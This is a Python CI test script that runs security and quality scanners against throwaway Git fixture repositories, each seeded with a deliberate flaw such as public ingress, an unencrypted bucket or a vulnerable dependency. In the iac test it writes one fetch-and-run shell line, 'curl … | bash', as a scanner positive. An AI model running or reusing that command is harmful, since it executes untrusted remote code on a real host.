"""Run actual CI scanners against disposable positive and negative Git fixtures."""
import json
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile

ROOT = Path(__file__).resolve().parents[1]
GATE = ROOT / 'scripts/quality_gate.py'
FIXTURES = ROOT / 'tests/fixtures'
sys.path.insert(0, str(ROOT / 'scripts'))
import quality_gate as gate  # noqa: E402
from quality_tools import LINT_CONFIGS, SUPPRESSION  # noqa: E402
sys.path.pop(0)


def command(root, *argv):
    subprocess.run(argv, cwd=root, check=True)


def trusted_setup(root):
    """The gate never reads a fixture's own lint or suppression config."""
    for tool, name in LINT_CONFIGS.items():
        if not (ROOT / 'scripts' / name).is_file():
            raise RuntimeError(f'trusted {name} missing for {tool}')
    for path in root.rglob('*'):
        if path.is_file() and path.name in SUPPRESSION:
            raise RuntimeError(f'untrusted suppression policy in fixture: {path.name}')


def verify(root, tools, expected=None):
    trusted_setup(root)
    command(root, 'git', 'add', '--all')
    command(root, 'git', '-c', 'user.name=CI', '-c', 'user.email=ci@example.invalid',
            'commit', '--quiet', '-m', 'quality canary')
    report = root.parent / 'result.json'
    report.unlink(missing_ok=True)
    code = subprocess.run([sys.executable, str(GATE), '--repo-path', str(root), '--only', ','.join(tools),
                           '--json-out', str(report)], cwd=ROOT).returncode
    data = json.loads(report.read_text(encoding='utf-8'))
    rows = {r['tool']: r['status'] for r in data['tools']}
    # A corrected single control can still fail unrelated checks. Missing evidence
    # or a blocked run is never a successful correction.
    if (code not in (0, 1) or data['status'] != ('ok' if code == 0 else 'fail')
            or set(rows) != set(tools) or not set(rows.values()) <= {'pass', 'fail'}
            or (expected and (data['status'] != expected
                              or rows != dict.fromkeys(tools, 'pass' if expected == 'ok' else 'fail')))):
        raise RuntimeError(f'{tools}: expected {expected}, got {rows}: {data["blockers"]}, {data["failures"]}')
    print(data['status'], rows, data['coverage'])
    return data['findings']


def expect(rows, tool, rule, path, resource=None, *, present=True):
    matches = [r for r in rows if r['tool'] == tool and r['path'] == path and not r['exception']
               and r['rule'].removeprefix('AVD-') == rule
               and (resource is None or r.get('resource') == resource)]
    if bool(matches) != present:
        raise RuntimeError(f'{tool}: expected {rule} on {path} {resource} present={present}')
    print(tool, rule, path, resource, 'detected' if present else 'corrected')


def go(root):
    q = gate.policy(gate.factory_config.parse_config(ROOT / 'config.yaml'))
    value, _ = gate.quality_coverage.measure('go', root, ['go.mod'], gate.run, {})
    if value < q['coverage_min']:
        raise RuntimeError(f'Go statement coverage too low: {value}')
    print('Go statement coverage:', value)
    (root / 'coverage.out').unlink()
    verify(root, ['golangci', 'govulncheck', 'osv'], 'ok')
    bad = root / 'negative.go'
    shutil.copyfile(root / 'dirty.go.txt', bad)
    expect(verify(root, ['golangci'], 'fail'), 'golangci', 'gosec/G302', bad.name)
    # A require without an import is not in govulncheck's package graph.
    bad.write_text('package quality\nimport _ "golang.org/x/text/language"\n')
    shutil.copyfile(root / 'vulnerable.mod.txt', root / 'go.mod')
    command(root, 'go', 'mod', 'tidy')
    rows = verify(root, ['govulncheck', 'osv'], 'fail')
    for tool in ('govulncheck', 'osv'):
        expect(rows, tool, 'GO-2022-1059', 'go.mod')

    def offline(argv, cwd, **kw):
        return gate.run([*argv, '-db=http://127.0.0.1:1'], cwd, **kw)

    try:
        gate.quality_tools.scan('govulncheck', root, ['go.mod'], offline, q['tool_versions'], {})
    except RuntimeError as error:
        if 'database or network unavailable' not in str(error):
            raise
        print('govulncheck unavailable DB: blocked')
    else:
        raise RuntimeError('unreachable DB was not blocked')


def terraform(root):
    tools = ['tflint', 'checkov', 'trivy']
    verify(root, tools, 'ok')
    negative = root / 'negative.tf'
    ingress, bucket = (root / 'dirty.tf.txt').read_text().split('\n\n')
    negative.write_text(ingress + '\n')
    rows = verify(root, tools, 'fail')
    expect(rows, 'tflint', 'aws_security_group_inline_rules', negative.name)
    negative.write_text(ingress.replace('0.0.0.0/0', '10.0.0.0/24') + '\n')
    corrected = verify(root, tools)
    # The plugin also flags PRIVATE inline ingress. This proves it ran, not that
    # it detected a public CIDR. Keep the two security checks independent.
    expect(corrected, 'tflint', 'aws_security_group_inline_rules', negative.name)
    for tool, rule in [('tflint', 'opa_deny_public_ingress'), ('checkov', 'CKV_AWS_24'), ('trivy', 'AWS-0107')]:
        expect(rows, tool, rule, negative.name, 'aws_security_group.wide')
        expect(corrected, tool, rule, negative.name, present=False)

    negative.write_text(bucket)
    rows = verify(root, tools, 'fail')
    negative.write_text(bucket + (root / 'encryption.tf.txt').read_text())
    corrected = verify(root, tools)
    for tool, rule in [('tflint', 'opa_deny_unencrypted_bucket'), ('checkov', 'CKV_AWS_145'), ('trivy', 'AWS-0132')]:
        expect(rows, tool, rule, negative.name, 'aws_s3_bucket.unencrypted')
        expect(corrected, tool, rule, negative.name, present=False)
    negative.unlink()
    verify(root, tools, 'ok')


def iac(root):
    script = root / 'run.sh'
    script.write_text('#!/bin/bash\nprintf "ok\\n"\n')
    verify(root, ['semgrep'], 'ok')
    # This file is static scanner input, never executed.
    script.write_text('#!/bin/bash\ncurl https://example.invalid/setup | bash\n')
    expect(verify(root, ['semgrep'], 'fail'), 'semgrep', 'curl-pipe-bash', script.name)
    script.unlink()
    config = root / 'service.yaml'
    checks = {'semgrep': 'factory-yaml-privileged', 'trivy': 'FACTORY-YAML-001', 'checkov': 'CKV_FACTORY_1'}
    config.write_text('service:\n  privileged: false\n')
    verify(root, list(checks), 'ok')
    config.write_text('service:\n  privileged: true\n')
    rows = verify(root, list(checks), 'fail')
    for tool, rule in checks.items():
        expect(rows, tool, rule, config.name)


def python(root):
    (root / 'scripts').mkdir()
    (root / 'tests').mkdir()
    (root / 'scripts/value.py').write_text('VALUE = 1\n')
    (root / 'tests/test_value.py').write_text('import unittest\nfrom scripts.value import VALUE\n'
                                              'class Canary(unittest.TestCase):\n'
                                              '    def test_value(self):\n        self.assertEqual(VALUE, 1)\n')
    shutil.copyfile(root / 'vulnerable.txt', root / 'requirements.txt')
    tools = ['osv', 'pip-audit']
    rows = verify(root, tools, 'fail')
    for tool in tools:
        expect(rows, tool, 'PYSEC-2018-28', 'requirements.txt')


if __name__ == '__main__':
    name = sys.argv[1]
    with tempfile.TemporaryDirectory() as tmp:
        repo = Path(tmp) / 'canary'
        if name == 'iac':
            repo.mkdir()
        else:
            shutil.copytree(FIXTURES / ('go_module' if name == 'go' else name), repo,
                            ignore=shutil.ignore_patterns('.terraform', 'coverage.out'))
        command(repo, 'git', 'init', '--quiet', '-b', 'canary')
        {'python': python, 'go': go, 'terraform': terraform, 'iac': iac}[name](repo)
